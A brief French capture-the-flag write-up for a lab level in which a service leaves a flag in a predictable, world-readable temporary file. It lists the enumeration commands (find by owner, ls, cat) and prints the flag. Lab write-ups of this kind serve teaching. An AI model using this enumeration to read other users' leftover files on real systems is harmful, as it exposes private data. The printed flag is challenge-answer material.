# Level02 — kourier : fichier temporaire world-readable

## Vulnérabilité
Le service `kourier` (tourne en tant que flag02) écrit le flag dans un fichier
temporaire prévisible `/tmp/kourier_delivery.tmp`, world-readable (-rw-r--r--),
et le laisse en place après usage. N'importe quel utilisateur peut le lire.

## Étapes
1. Connexion en level02 (mdp = flag de level01).
2. Indice README :
   $ cat ~/README
   A Kourier never loses a package. Even after delivery.
3. Recherche de ce qui appartient à flag02 :
   $ find / -user flag02 2>/dev/null
   → /proc/567 (service kourier, PID 567)
   → /tmp/kourier_delivery.tmp        ← fichier temp possédé par flag02
4. Permissions du fichier :
   $ ls -la /tmp/kourier_delivery.tmp
   -rw-r--r-- 1 flag02 flag02 27 ... /tmp/kourier_delivery.tmp   ← world-readable
5. Lecture directe du flag :
   $ cat /tmp/kourier_delivery.tmp
   qi0mauch9ahksha8b6dfe3p0kq

## Preuve que kourier écrit bien ce fichier
$ strings /opt/snowcrash/level02/kourier | grep kourier